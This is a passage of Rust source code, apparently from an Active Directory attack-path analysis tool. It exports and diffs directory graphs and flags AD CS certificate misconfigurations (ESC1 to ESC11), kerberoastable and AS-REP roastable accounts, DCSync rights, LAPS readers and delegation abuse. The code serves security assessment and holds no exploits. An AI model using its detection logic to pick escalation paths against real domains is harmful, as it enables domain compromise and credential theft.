                row.text.push_str(" --> ");
            }
            ui_append_node_ref(graph, state, node_id, &mut row);
            if let Some(edge_id) = path.edges.get(pos) {
                if graph.edge(*edge_id).is_some() {
                    row.text.push_str(" --> ");
                    ui_append_edge_kind_ref(graph, *edge_id, &mut row);
                }
            }
        }
        if let Some(first) = path.nodes.first() {
            clicks.insert(line_index, UiClickAction::OpenNode(*first));
        }
        lines.push(row);
    }
    (lines, clicks)
}

fn ui_stats_for_nodes(graph: &Graph, ids: &[NodeId]) -> UiStats {
    let mut stats = UiStats {
        rows: ids.len(),
        ..UiStats::default()
    };
    for id in ids {
        stats.add_node(graph, *id);
    }
    stats
}

fn ui_stats_for_edges(graph: &Graph, ids: &[EdgeId]) -> UiStats {
    let mut stats = UiStats {
        rows: ids.len(),
        edges: ids.len(),
        ..UiStats::default()
    };
    let mut nodes = BTreeSet::new();
    for id in ids {
        if let Some(edge) = graph.edge(*id) {
            nodes.insert(edge.src);
            nodes.insert(edge.dst);
        }
    }
    for id in nodes {
        stats.add_node(graph, id);
    }
    stats
}

fn ui_stats_for_paths(graph: &Graph, paths: &[abh_algorithms::PathResult]) -> UiStats {
    let mut stats = UiStats {
        rows: paths.len(),
        paths: paths.len(),
        ..UiStats::default()
    };
    let mut nodes = BTreeSet::new();
    let mut edges = BTreeSet::new();
    for path in paths {
        nodes.extend(path.nodes.iter().copied());
        edges.extend(path.edges.iter().copied());
    }
    stats.edges = edges.len();
    for id in nodes {
        stats.add_node(graph, id);
    }
    stats
}

fn resolve_optional_node(
    graph: &Graph,
    label: &str,
    value: Option<&str>,
) -> Result<Option<NodeId>> {
    value
        .map(|value| {
            graph
                .resolve_node(value)
                .with_context(|| format!("{label} not found: {value}"))
        })
        .transpose()
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Redaction {
    None,
    Names,
    Domains,
    Sids,
    Descriptions,
    All,
}

impl Redaction {
    fn from_option(value: Option<&str>) -> Result<Self> {
        match value.map(str::to_ascii_lowercase).as_deref() {
            None | Some("none") | Some("false") => Ok(Self::None),
            Some("names") => Ok(Self::Names),
            Some("domains") => Ok(Self::Domains),
            Some("sids") => Ok(Self::Sids),
            Some("descriptions") => Ok(Self::Descriptions),
            Some("all") | Some("true") => Ok(Self::All),
            Some(value) => bail!("unsupported redaction mode: {value}"),
        }
    }

    fn redact_name(self, value: &str, id: NodeId) -> String {
        match self {
            Self::Names | Self::All => format!("NODE-{id}"),
            Self::Domains => redact_domains(value),
            _ => value.to_owned(),
        }
    }

    fn redact_sid(self, value: &str) -> String {
        match self {
            Self::Sids | Self::All => "S-REDACTED".to_owned(),
            _ => value.to_owned(),
        }
    }

    fn redact_property(self, key: &str, value: &str) -> String {
        let key = key.to_ascii_lowercase();
        if matches!(self, Self::All) {
            return "<redacted>".to_owned();
        }
        if matches!(self, Self::Descriptions) && key.contains("description") {
            return "<redacted>".to_owned();
        }
        if matches!(self, Self::Sids) && (key.contains("sid") || value.starts_with("S-1-")) {
            return "S-REDACTED".to_owned();
        }
        if matches!(self, Self::Domains) {
            return redact_domains(value);
        }
        value.to_owned()
    }
}

fn redact_domains(value: &str) -> String {
    value
        .split('@')
        .enumerate()
        .map(|(idx, part)| {
            if idx == 0 {
                part.to_owned()
            } else {
                "REDACTED.DOMAIN".to_owned()
            }
        })
        .collect::<Vec<_>>()
        .join("@")
}

#[derive(Debug, Clone, Serialize)]
struct CertFinding {
    check: String,
    node_id: Option<NodeId>,
    node_name: Option<String>,
    edge_id: Option<EdgeId>,
    principal: Option<String>,
    target: Option<String>,
    reason: String,
}

fn cert_esc_findings(graph: &Graph) -> Vec<CertFinding> {
    let mut findings = Vec::new();
    for edge in &graph.edges {
        if let Some(check) = cert_check_for_edge(edge.kind) {
            findings.push(CertFinding {
                check: check.to_owned(),
                node_id: Some(edge.dst),
                node_name: Some(node_display_name(graph, edge.dst)),
                edge_id: Some(edge.id),
                principal: Some(node_display_name(graph, edge.src)),
                target: Some(node_display_name(graph, edge.dst)),
                reason: format!("{} relationship to certificate object", edge.kind),
            });
        }
    }

    for node in &graph.nodes {
        if !is_certificate_node(node.kind) {
            continue;
        }
        let props = node_props_text(graph, node.id);
        let has_enrollment = graph
            .incoming_edges(node.id)
            .any(|edge| matches!(edge.kind, EdgeKind::Enroll | EdgeKind::AutoEnroll));
        let auth_eku = props_contains_any(
            &props,
            &[
                "client authentication",
                "1.3.6.1.5.5.7.3.2",
                "smart card logon",
                "1.3.6.1.4.1.311.20.2.2",
                "pkinit",
            ],
        );
        if has_enrollment
            && props_boolish(&props, &["enrolleesuppliessubject", "supplysubject"])
            && auth_eku
        {
            findings.push(cert_node_finding(
                graph,
                node.id,
                "ESC1",
                "enrollment, enrollee-supplied subject, and authentication EKU",
            ));
        }
        if has_enrollment && props_contains_any(&props, &["any purpose", "2.5.29.37.0"]) {
            findings.push(cert_node_finding(
                graph,
                node.id,
                "ESC2",
                "enrollment with any-purpose certificate usage",
            ));
        }
        if has_enrollment
            && props_contains_any(
                &props,
                &[
                    "certificate request agent",
                    "1.3.6.1.4.1.311.20.2.1",
                    "enrollment agent",
                ],
            )
        {
            findings.push(cert_node_finding(
                graph,
                node.id,
                "ESC3",
                "enrollment agent capability",
            ));
        }
        if graph
            .incoming_edges(node.id)
            .any(|edge| is_acl_edge(edge.kind))
        {
            findings.push(cert_node_finding(
                graph,
                node.id,
                "ESC4",
                "dangerous ACL on certificate object",
            ));
        }
        if matches!(
            node.kind,
            NodeKind::EnterpriseCA | NodeKind::RootCA | NodeKind::AIACA | NodeKind::NTAuthStore
        ) && graph
            .incoming_edges(node.id)
            .any(|edge| is_acl_edge(edge.kind))
        {
            findings.push(cert_node_finding(
                graph,
                node.id,
                "ESC5",
                "dangerous ACL on AD CS infrastructure object",
            ));
        }
        if props_boolish(&props, &["enablesan", "userspecifiedsan", "allowsan"]) {
            findings.push(cert_node_finding(
                graph,
                node.id,
                "ESC6",
                "CA or template allows user-specified SAN",
            ));
        }
        if props_boolish(&props, &["webenrollment", "adcsweb", "httpenabled"]) {
            findings.push(cert_node_finding(
                graph,
                node.id,
                "ESC8",
                "web enrollment indicator present",
            ));
        }
        for esc in ["ESC9", "ESC10", "ESC11"] {
            if props_contains_any(&props, &[&esc.to_ascii_lowercase()]) {
                findings.push(cert_node_finding(
                    graph,
                    node.id,
                    esc,
                    "ESC property indicator",
                ));
            }
        }
    }
    findings
}

fn cert_check_for_edge(kind: EdgeKind) -> Option<&'static str> {
    match kind {
        EdgeKind::ESC1 => Some("ESC1"),
        EdgeKind::ESC2 => Some("ESC2"),
        EdgeKind::ESC3 => Some("ESC3"),
        EdgeKind::ESC4 => Some("ESC4"),
        EdgeKind::ESC5 => Some("ESC5"),
        EdgeKind::ESC6 => Some("ESC6"),
        EdgeKind::ESC7 | EdgeKind::ManageCA | EdgeKind::ManageCertificates => Some("ESC7"),
        EdgeKind::ESC8 => Some("ESC8"),
        EdgeKind::ESC9 => Some("ESC9"),
        EdgeKind::ESC10 => Some("ESC10"),
        EdgeKind::ESC11 => Some("ESC11"),
        EdgeKind::Enroll | EdgeKind::AutoEnroll => Some("Enrollment"),
        _ => None,
    }
}

fn is_certificate_node(kind: NodeKind) -> bool {
    matches!(
        kind,
        NodeKind::CertTemplate
            | NodeKind::EnterpriseCA
            | NodeKind::RootCA
            | NodeKind::AIACA
            | NodeKind::NTAuthStore
    )
}

fn cert_node_finding(graph: &Graph, node_id: NodeId, check: &str, reason: &str) -> CertFinding {
    CertFinding {
        check: check.to_owned(),
        node_id: Some(node_id),
        node_name: Some(node_display_name(graph, node_id)),
        edge_id: None,
        principal: None,
        target: Some(node_display_name(graph, node_id)),
        reason: reason.to_owned(),
    }
}

fn node_props_text(graph: &Graph, node_id: NodeId) -> BTreeMap<String, String> {
    graph
        .node_props
        .get(node_id as usize)
        .into_iter()
        .flat_map(|props| props.iter())
        .map(|(key, value)| {
            (
                graph.str(*key).to_ascii_lowercase(),
                graph.property_as_string(value).to_ascii_lowercase(),
            )
        })
        .collect()
}

fn props_boolish(props: &BTreeMap<String, String>, keys: &[&str]) -> bool {
    keys.iter().any(|needle| {
        props.iter().any(|(key, value)| {
            key.contains(&needle.to_ascii_lowercase())
                && matches!(value.as_str(), "true" | "1" | "yes" | "enabled")
        })
    })
}

fn props_contains_any(props: &BTreeMap<String, String>, needles: &[&str]) -> bool {
    props.iter().any(|(key, value)| {
        needles.iter().any(|needle| {
            let needle = needle.to_ascii_lowercase();
            key.contains(&needle) || value.contains(&needle)
        })
    })
}

fn format_cert_findings(findings: &[CertFinding], format: OutputFormat) -> Result<String> {
    match format {
        OutputFormat::Json => Ok(serde_json::to_string_pretty(findings)?),
        OutputFormat::Jsonl => Ok(findings
            .iter()
            .map(serde_json::to_string)
            .collect::<std::result::Result<Vec<_>, _>>()?
            .join("\n")),
        OutputFormat::Csv => {
            let mut writer = csv::Writer::from_writer(Vec::new());
            for finding in findings {
                writer.serialize(finding)?;
            }
            Ok(String::from_utf8(writer.into_inner()?)?)
        }
        OutputFormat::Markdown => {
            let mut out =
                String::from("| Check | Principal | Target | Reason |\n|---|---|---|---|\n");
            for finding in findings {
                out.push_str(&format!(
                    "| {} | {} | {} | {} |\n",
                    finding.check,
                    finding.principal.as_deref().unwrap_or(""),
                    finding.target.as_deref().unwrap_or(""),
                    finding.reason
                ));
            }
            Ok(out)
        }
        _ => {
            if findings.is_empty() {
                return Ok("No certificate ESC findings".to_owned());
            }
            Ok(findings
                .iter()
                .map(|finding| {
                    format!(
                        "{:<8} {:<32} {:<32} {}",
                        finding.check,
                        finding.principal.as_deref().unwrap_or("-"),
                        finding.target.as_deref().unwrap_or("-"),
                        finding.reason
                    )
                })
                .collect::<Vec<_>>()
                .join("\n"))
        }
    }
}

#[derive(Debug, Clone, Serialize)]
struct ExportNode {
    id: NodeId,
    kind: NodeKind,
    name: String,
    object_id: Option<String>,
    sid: Option<String>,
    distinguished_name: Option<String>,
}

#[derive(Debug, Clone, Serialize)]
struct ExportEdge {
    id: EdgeId,
    kind: EdgeKind,
    source: NodeId,
    source_name: String,
    target: NodeId,
    target_name: String,
}

fn export_node(graph: &Graph, id: NodeId, redaction: Redaction) -> Option<ExportNode> {
    let node = graph.node(id)?;
    Some(ExportNode {
        id,
        kind: node.kind,
        name: redaction.redact_name(graph.str(node.primary_name), id),
        object_id: node
            .object_id
            .map(|value| redaction.redact_sid(graph.str(value))),
        sid: node.sid.map(|value| redaction.redact_sid(graph.str(value))),
        distinguished_name: node
            .distinguished_name
            .map(|value| redaction.redact_name(graph.str(value), id)),
    })
}

fn export_edge(graph: &Graph, id: EdgeId, redaction: Redaction) -> Option<ExportEdge> {
    let edge = graph.edge(id)?;
    Some(ExportEdge {
        id,
        kind: edge.kind,
        source: edge.src,
        source_name: redaction.redact_name(graph.node_name(edge.src), edge.src),
        target: edge.dst,
        target_name: redaction.redact_name(graph.node_name(edge.dst), edge.dst),
    })
}

fn export_graph(
    graph: &Graph,
    format: OutputFormat,
    nodes: bool,
    edges: bool,
    redaction: Redaction,
) -> Result<String> {
    let include_nodes = nodes || !edges;
    let include_edges = edges || !nodes;
    let node_views = if include_nodes {
        graph
            .nodes
            .iter()
            .filter_map(|node| export_node(graph, node.id, redaction))
            .collect::<Vec<_>>()
    } else {
        Vec::new()
    };
    let edge_views = if include_edges {
        graph
            .edges
            .iter()
            .filter_map(|edge| export_edge(graph, edge.id, redaction))
            .collect::<Vec<_>>()
    } else {
        Vec::new()
    };

    export_graph_views(
        graph,
        format,
        &node_views,
        &edge_views,
        nodes,
        edges,
        redaction,
    )
}

fn export_paths(
    graph: &Graph,
    paths: &[PathResult],
    format: OutputFormat,
    nodes: bool,
    edges: bool,
    redaction: Redaction,
) -> Result<String> {
    if redaction == Redaction::None
        && !nodes
        && !edges
        && matches!(
            format,
            OutputFormat::Json
                | OutputFormat::Jsonl
                | OutputFormat::Markdown
                | OutputFormat::Dot
                | OutputFormat::Table
        )
    {
        return format_paths(graph, paths, format);
    }

    let include_nodes = nodes || !edges;
    let include_edges = edges || !nodes;
    let mut node_ids = BTreeSet::new();
    let mut edge_ids = BTreeSet::new();
    for path in paths {
        if include_nodes {
            node_ids.extend(path.nodes.iter().copied());
        }
        if include_edges {
            edge_ids.extend(path.edges.iter().copied());
        }
    }
    let node_views = node_ids
        .into_iter()
        .filter_map(|id| export_node(graph, id, redaction))
        .collect::<Vec<_>>();
    let edge_views = edge_ids
        .into_iter()
        .filter_map(|id| export_edge(graph, id, redaction))
        .collect::<Vec<_>>();

    export_graph_views(
        graph,
        format,
        &node_views,
        &edge_views,
        nodes,
        edges,
        redaction,
    )
}

fn export_graph_views(
    graph: &Graph,
    format: OutputFormat,
    node_views: &[ExportNode],
    edge_views: &[ExportEdge],
    requested_nodes: bool,
    requested_edges: bool,
    redaction: Redaction,
) -> Result<String> {
    match format {
        OutputFormat::Json => Ok(serde_json::to_string_pretty(&json!({
            "nodes": node_views,
            "edges": edge_views,
        }))?),
        OutputFormat::Jsonl => {
            let mut lines = Vec::new();
            for node in node_views {
                lines.push(serde_json::to_string(
                    &json!({"type": "node", "node": node}),
                )?);
            }
            for edge in edge_views {
                lines.push(serde_json::to_string(
                    &json!({"type": "edge", "edge": edge}),
                )?);
            }
            Ok(lines.join("\n"))
        }
        OutputFormat::Csv => export_csv(node_views, edge_views, requested_nodes, requested_edges),
        OutputFormat::Markdown => export_markdown(graph, node_views, edge_views),
        OutputFormat::Dot => export_dot(node_views, edge_views),
        OutputFormat::GraphMl => export_graphml(node_views, edge_views),
        OutputFormat::OpenGraph => export_opengraph(graph, node_views, edge_views, redaction),
        OutputFormat::Table => export_markdown(graph, node_views, edge_views),
    }
}

fn export_csv(
    nodes: &[ExportNode],
    edges: &[ExportEdge],
    requested_nodes: bool,
    requested_edges: bool,
) -> Result<String> {
    if requested_nodes && requested_edges {
        bail!("CSV export supports either --nodes or --edges, not both");
    }
    if requested_edges {
        let mut writer = csv::Writer::from_writer(Vec::new());
        for edge in edges {
            writer.serialize(edge)?;
        }
        return Ok(String::from_utf8(writer.into_inner()?)?);
    }
    let mut writer = csv::Writer::from_writer(Vec::new());
    for node in nodes {
        writer.serialize(node)?;
    }
    Ok(String::from_utf8(writer.into_inner()?)?)
}

fn export_markdown(graph: &Graph, nodes: &[ExportNode], edges: &[ExportEdge]) -> Result<String> {
    let stats = stats_view(graph, true, true);
    let mut out = String::from("# ABH Graph Export\n\n");
    out.push_str(&format_stats(&stats, OutputFormat::Markdown)?);
    if !nodes.is_empty() {
        out.push_str("\n\n## Nodes\n\n| Id | Kind | Name |\n|---:|---|---|\n");
        for node in nodes {
            out.push_str(&format!(
                "| {} | {} | {} |\n",
                node.id, node.kind, node.name
            ));
        }
    }
    if !edges.is_empty() {
        out.push_str("\n\n## Edges\n\n| Id | Kind | Source | Target |\n|---:|---|---|---|\n");
        for edge in edges {
            out.push_str(&format!(
                "| {} | {} | {} | {} |\n",
                edge.id, edge.kind, edge.source_name, edge.target_name
            ));
        }
    }
    Ok(out)
}

fn export_dot(nodes: &[ExportNode], edges: &[ExportEdge]) -> Result<String> {
    let mut out = String::from("digraph abh_export {\n  rankdir=LR;\n");
    for node in nodes {
        out.push_str(&format!(
            "  n{} [label=\"{}\\n{}\"];\n",
            node.id,
            dot_escape(node.kind.as_str()),
            dot_escape(&node.name)
        ));
    }
    for edge in edges {
        out.push_str(&format!(
            "  n{} -> n{} [label=\"{}\"];\n",
            edge.source,
            edge.target,
            dot_escape(edge.kind.as_str())
        ));
    }
    out.push_str("}\n");
    Ok(out)
}

fn export_graphml(nodes: &[ExportNode], edges: &[ExportEdge]) -> Result<String> {
    let mut out = String::from(
        "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<graphml xmlns=\"http://graphml.graphdrawing.org/xmlns\">\n  <graph edgedefault=\"directed\">\n",
    );
    for node in nodes {
        out.push_str(&format!(
            "    <node id=\"n{}\"><data key=\"kind\">{}</data><data key=\"name\">{}</data></node>\n",
            node.id,
            xml_escape(node.kind.as_str()),
            xml_escape(&node.name)
        ));
    }
    for edge in edges {
        out.push_str(&format!(
            "    <edge id=\"e{}\" source=\"n{}\" target=\"n{}\"><data key=\"kind\">{}</data></edge>\n",
            edge.id,
            edge.source,
            edge.target,
            xml_escape(edge.kind.as_str())
        ));
    }
    out.push_str("  </graph>\n</graphml>\n");
    Ok(out)
}

fn export_opengraph(
    graph: &Graph,
    nodes: &[ExportNode],
    edges: &[ExportEdge],
    redaction: Redaction,
) -> Result<String> {
    let nodes = nodes
        .iter()
        .map(|node| {
            let id = node
                .object_id
                .clone()
                .unwrap_or_else(|| node.id.to_string());
            json!({
                "id": id,
                "kind": node.kind.as_str(),
                "properties": redacted_node_properties(graph, node.id, redaction)
            })
        })
        .collect::<Vec<_>>();
    let edges = edges
        .iter()
        .map(|edge| {
            json!({
                "source": edge.source,
                "target": edge.target,
                "kind": edge.kind.as_str()
            })
        })
        .collect::<Vec<_>>();
    Ok(serde_json::to_string_pretty(
        &json!({ "nodes": nodes, "edges": edges }),
    )?)
}

fn redacted_node_properties(
    graph: &Graph,
    id: NodeId,
    redaction: Redaction,
) -> serde_json::Map<String, serde_json::Value> {
    let mut map = serde_json::Map::new();
    if let Some(props) = graph.node_props.get(id as usize) {
        for (key, value) in props {
            let key = graph.str(*key);
            let value = graph.property_as_string(value);
            map.insert(
                key.to_owned(),
                serde_json::Value::String(redaction.redact_property(key, &value)),
            );
        }
    }
    map
}

fn dot_escape(value: &str) -> String {
    value.replace('\\', "\\\\").replace('"', "\\\"")
}

fn xml_escape(value: &str) -> String {
    value
        .replace('&', "&amp;")
        .replace('<', "&lt;")
        .replace('>', "&gt;")
        .replace('"', "&quot;")
        .replace('\'', "&apos;")
}

#[derive(Debug, Clone, Serialize)]
struct DiffReport {
    new_nodes: Vec<String>,
    removed_nodes: Vec<String>,
    new_edges: Vec<String>,
    removed_edges: Vec<String>,
    new_attack_paths: Vec<String>,
    removed_attack_paths: Vec<String>,
    new_dangerous_acls: Vec<String>,
    new_tier_zero_exposure: Vec<String>,
}

fn diff_graphs(old_graph: &Graph, new_graph: &Graph, redaction: Redaction) -> DiffReport {
    let old_nodes = node_signature_set(old_graph, redaction);
    let new_nodes = node_signature_set(new_graph, redaction);
    let old_edges = edge_signature_set(old_graph, redaction);
    let new_edges = edge_signature_set(new_graph, redaction);
    let old_paths = path_signature_set(old_graph, redaction);
    let new_paths = path_signature_set(new_graph, redaction);
    let old_dangerous = dangerous_acl_signature_set(old_graph, redaction);
    let new_dangerous = dangerous_acl_signature_set(new_graph, redaction);

    DiffReport {
        new_nodes: set_difference(&new_nodes, &old_nodes),
        removed_nodes: set_difference(&old_nodes, &new_nodes),
        new_edges: set_difference(&new_edges, &old_edges),
        removed_edges: set_difference(&old_edges, &new_edges),
        new_attack_paths: set_difference(&new_paths, &old_paths),
        removed_attack_paths: set_difference(&old_paths, &new_paths),
        new_dangerous_acls: set_difference(&new_dangerous, &old_dangerous),
        new_tier_zero_exposure: tier_zero_exposure(new_graph, redaction)
            .difference(&tier_zero_exposure(old_graph, redaction))
            .cloned()
            .collect(),
    }
}

fn node_signature_set(graph: &Graph, redaction: Redaction) -> BTreeSet<String> {
    graph
        .nodes
        .iter()
        .map(|node| {
            let identity = node
                .object_id
                .or(node.sid)
                .map(|id| redaction.redact_sid(graph.str(id)))
                .unwrap_or_else(|| redaction.redact_name(graph.str(node.primary_name), node.id));
            format!("{}:{identity}", node.kind)
        })
        .collect()
}

fn edge_signature_set(graph: &Graph, redaction: Redaction) -> BTreeSet<String> {
    graph
        .edges
        .iter()
        .map(|edge| {
            format!(
                "{}:{}->{}",
                edge.kind,
                redaction.redact_name(graph.node_name(edge.src), edge.src),
                redaction.redact_name(graph.node_name(edge.dst), edge.dst)
            )
        })
        .collect()
}

fn dangerous_acl_signature_set(graph: &Graph, redaction: Redaction) -> BTreeSet<String> {
    graph
        .edges
        .iter()
        .filter(|edge| is_acl_edge(edge.kind))
        .map(|edge| {
            format!(
                "{}:{}->{}",
                edge.kind,
                redaction.redact_name(graph.node_name(edge.src), edge.src),
                redaction.redact_name(graph.node_name(edge.dst), edge.dst)
            )
        })
        .collect()
}

fn path_signature_set(graph: &Graph, redaction: Redaction) -> BTreeSet<String> {
    let starts = graph.bitmap("owned").iter().collect::<Vec<_>>();
    let targets = graph.bitmap("tier_zero").iter().collect::<Vec<_>>();
    shortest_paths(
        graph,
        &starts,
        &targets,
        PathOptions {
            profile: EdgeProfile::Attack,
            max_depth: 8,
            limit: 100,
        },
    )
    .into_iter()
    .map(|path| {
        path.nodes
            .iter()
            .map(|id| redaction.redact_name(graph.node_name(*id), *id))
            .collect::<Vec<_>>()
            .join(" -> ")
    })
    .collect()
}

fn tier_zero_exposure(graph: &Graph, redaction: Redaction) -> BTreeSet<String> {
    let tier_zero = graph.bitmap("tier_zero");
    graph
        .edges
        .iter()
        .filter(|edge| tier_zero.contains(edge.dst) && is_acl_edge(edge.kind))
        .map(|edge| {
            format!(
                "{}:{}->{}",
                edge.kind,
                redaction.redact_name(graph.node_name(edge.src), edge.src),
                redaction.redact_name(graph.node_name(edge.dst), edge.dst)
            )
        })
        .collect()
}

fn set_difference(left: &BTreeSet<String>, right: &BTreeSet<String>) -> Vec<String> {
    left.difference(right).cloned().collect()
}

fn format_diff_report(report: &DiffReport, format: OutputFormat) -> Result<String> {
    match format {
        OutputFormat::Json => Ok(serde_json::to_string_pretty(report)?),
        OutputFormat::Jsonl => Ok(serde_json::to_string(report)?),
        OutputFormat::Markdown => diff_markdown(report),
        _ => {
            let mut out = String::new();
            out.push_str(&format!("New nodes: {}\n", report.new_nodes.len()));
            out.push_str(&format!("Removed nodes: {}\n", report.removed_nodes.len()));
            out.push_str(&format!("New edges: {}\n", report.new_edges.len()));
            out.push_str(&format!("Removed edges: {}\n", report.removed_edges.len()));
            out.push_str(&format!(
                "New attack paths: {}\n",
                report.new_attack_paths.len()
            ));
            out.push_str(&format!(
                "New dangerous ACLs: {}\n",
                report.new_dangerous_acls.len()
            ));
            out.push_str(&format!(
                "New tier-zero exposure: {}\n",
                report.new_tier_zero_exposure.len()
            ));
            Ok(out)
        }
    }
}

fn diff_markdown(report: &DiffReport) -> Result<String> {
    let mut out = String::from("# ABH Diff Report\n\n");
    for (title, values) in [
        ("New nodes", &report.new_nodes),
        ("Removed nodes", &report.removed_nodes),
        ("New edges", &report.new_edges),
        ("Removed edges", &report.removed_edges),
        ("New attack paths", &report.new_attack_paths),
        ("Removed attack paths", &report.removed_attack_paths),
        ("New dangerous ACLs", &report.new_dangerous_acls),
        ("New tier-zero exposure", &report.new_tier_zero_exposure),
    ] {
        out.push_str(&format!("## {title} ({})\n\n", values.len()));
        for value in values.iter().take(200) {
            out.push_str(&format!("- `{value}`\n"));
        }
        if values.len() > 200 {
            out.push_str(&format!("- ... {} more\n", values.len() - 200));
        }
        out.push('\n');
    }
    Ok(out)
}

fn markdown_report(graph: &Graph, redaction: Redaction) -> Result<String> {
    let stats = stats_view(graph, true, true);
    let dangerous = graph
        .edges
        .iter()
        .filter(|edge| is_acl_edge(edge.kind))
        .count();
    let kerberoast = graph
        .nodes
        .iter()
        .filter(|node| {
            node.kind == NodeKind::User
                && graph.node_enabled(node.id) == Some(true)
                && node.flags.contains(NodeFlags::KERBEROASTABLE)
        })
        .count();
    let asrep = graph
        .nodes
        .iter()
        .filter(|node| {
            node.kind == NodeKind::User
                && graph.node_enabled(node.id) == Some(true)
                && node.flags.contains(NodeFlags::ASREP_ROASTABLE)
        })
        .count();
    let cert = cert_esc_findings(graph);
    let owned_paths = run_path(graph, "owned", "tier0", "attack", 8, 10)?;
    let mut out = String::from("# ABH Security Report\n\n");
    out.push_str("## Summary\n\n");
    out.push_str(&format_stats(&stats, OutputFormat::Markdown)?);
    out.push_str("\n\n## Findings\n\n");
    out.push_str(&format!("- Dangerous ACLs: {dangerous}\n"));
    out.push_str(&format!("- Kerberoastable users: {kerberoast}\n"));
    out.push_str(&format!("- AS-REP roastable users: {asrep}\n"));
    out.push_str(&format!("- Certificate findings: {}\n", cert.len()));
    out.push_str(&format!(
        "- Owned-to-tier-zero paths: {}\n",
        owned_paths.len()
    ));
    out.push_str("\n## Certificate ESC Findings\n\n");
    out.push_str(&format_cert_findings(&cert, OutputFormat::Markdown)?);
    if !owned_paths.is_empty() {
        out.push_str("\n## Owned To Tier Zero\n\n");
        let mut redacted = owned_paths.clone();
        if redaction != Redaction::None {
            for path in &mut redacted {
                path.risk = "redacted path reaches tier-zero target".to_owned();
            }
        }
        out.push_str(&format_paths(graph, &redacted, OutputFormat::Markdown)?);
    }
    Ok(out)
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum BloodRelationshipOutput {
    Compressed,
    Full,
}

fn blood_report(graph: &Graph) -> Result<String> {
    blood_report_with_owned_mode(graph, None, BloodRelationshipOutput::Compressed)
}

fn blood_report_uncompressed(graph: &Graph) -> Result<String> {
    blood_report_with_owned_mode(graph, None, BloodRelationshipOutput::Full)
}

#[cfg(test)]
fn blood_report_with_owned(
    graph: &Graph,
    extra_owned: Option<&BTreeSet<NodeId>>,
) -> Result<String> {
    blood_report_with_owned_mode(graph, extra_owned, BloodRelationshipOutput::Compressed)
}

fn blood_report_with_owned_mode(
    graph: &Graph,
    extra_owned: Option<&BTreeSet<NodeId>>,
    relationship_output: BloodRelationshipOutput,
) -> Result<String> {
    let text = blood_report_raw_with_mode(graph, relationship_output)?;
    Ok(blood_mark_owned_names(graph, &text, extra_owned))
}

fn blood_report_raw_with_mode(
    graph: &Graph,
    relationship_output: BloodRelationshipOutput,
) -> Result<String> {
    let admin_groups = blood_domain_admin_groups(graph);
    let admin_members = blood_recursive_members(graph, &admin_groups);
    let admin_users = admin_members
        .iter()
        .copied()
        .filter(|id| {
            graph
                .node(*id)
                .is_some_and(|node| node.kind == NodeKind::User)
        })
        .collect::<BTreeSet<_>>();

    let mut out = String::new();
    append_blood_section(
        &mut out,
        "Enumerating all domains admins (rid:512|519|544) (recursive)",
        blood_domain_admin_lines(graph, &admin_groups, &admin_users),
    );
    append_blood_section(
        &mut out,
        "Shortest Paths to High-Value Targets",
        blood_shortest_paths_to_high_value_lines(graph),
    );
    append_blood_section(
        &mut out,
        "ADCS Abuse Summary",
        blood_adcs_summary_lines(graph),
    );
    append_blood_section(
        &mut out,
        "Cross-Domain / Trust Paths",
        blood_relationship_output_lines(
            graph,
            blood_trust_path_entries(graph),
            relationship_output,
        ),
    );
    append_blood_section(
        &mut out,
        "Enumerating privileges SPN",
        blood_spn_lines(graph, Some(&admin_users)),
    );
    append_blood_section(
        &mut out,
        "Enumerating privileges AS REP ROAST",
        blood_asrep_lines(graph, Some(&admin_users)),
    );
    append_blood_section(
        &mut out,
        "Enumerating all SPN",
        blood_spn_lines(graph, None),
    );
    append_blood_section(
        &mut out,
        "Enumerating AS-REP ROSTING",
        blood_asrep_lines(graph, None),
    );
    append_blood_section(
        &mut out,
        "Enumerating Unconstrained user account",
        blood_unconstrained_user_lines(graph),
    );
    append_blood_section(
        &mut out,
        "Enumerating Constrained user account",
        blood_relationship_output_lines(
            graph,
            blood_constrained_entries(graph, NodeKind::User),
            relationship_output,
        ),
    );
    append_blood_section(
        &mut out,
        "Enumerating Constrained computer",
        blood_relationship_output_lines(
            graph,
            blood_constrained_entries(graph, NodeKind::Computer),
            relationship_output,
        ),
    );
    append_blood_section(
        &mut out,
        "Enumerating Unconstrained computer (DC)",
        blood_unconstrained_computer_lines(graph, true),
    );
    append_blood_section(
        &mut out,
        "Enumerating Unconstrained computer (not a DC)",
        blood_unconstrained_computer_lines(graph, false),
    );
    append_blood_section(
        &mut out,
        "Resource-Based Constrained Delegation abuse",
        blood_relationship_output_lines(
            graph,
            blood_edge_entries(graph, "RBCD abuse", &[EdgeKind::AllowedToAct], None),
            relationship_output,
        ),
    );
    append_blood_section(
        &mut out,
        "Can configure Resource-Based Constrained Delegation",
        blood_relationship_output_lines(
            graph,
            blood_configure_rbcd_entries(graph),
            relationship_output,
        ),
    );
    append_blood_section(
        &mut out,
        "Non-Admins who can DCSYNC",
        blood_relationship_output_lines(
            graph,
            blood_dcsync_entries(graph, &admin_members),
            relationship_output,
        ),
    );
    append_blood_section(
        &mut out,
        "LAPS Readers",
        blood_relationship_output_lines(
            graph,
            blood_edge_entries(
                graph,
                "LAPS",
                &[EdgeKind::ReadLAPSPassword, EdgeKind::SyncLAPSPassword],
                None,
            ),
            relationship_output,
        ),
    );
    append_blood_section(
        &mut out,
        "relationships - testing which group can do what to others (all)",
        blood_relationship_output_lines(
            graph,
            blood_relationship_entries(graph, Some(NodeKind::Group), None, false),
            relationship_output,
        ),
    );
    append_blood_section(
        &mut out,
        "relationships - testing which (non admins) users can do what to others (all)",
        blood_relationship_output_lines(
            graph,
            blood_relationship_entries(graph, Some(NodeKind::User), Some(&admin_members), true),
            relationship_output,
        ),
    );
    append_blood_stats_section(&mut out, graph, &admin_users);
    Ok(out)
}

fn blood_mark_owned_names(
    graph: &Graph,
    text: &str,
    extra_owned: Option<&BTreeSet<NodeId>>,
) -> String {
    let mut owned = graph.bitmap("owned").iter().collect::<BTreeSet<_>>();
    if let Some(extra_owned) = extra_owned {
        owned.extend(
            extra_owned
                .iter()
                .copied()
                .filter(|id| graph.node(*id).is_some()),
        );
    }
    if owned.is_empty() {
        return text.to_owned();
    }

    let mut names = owned
        .into_iter()
        .map(|id| graph.node_name(id).to_owned())
        .filter(|name| !name.is_empty())
        .collect::<Vec<_>>();
    names.sort_by(|left, right| right.len().cmp(&left.len()).then_with(|| left.cmp(right)));
    names.dedup();

    let mut marked = text.to_owned();
    for name in names {
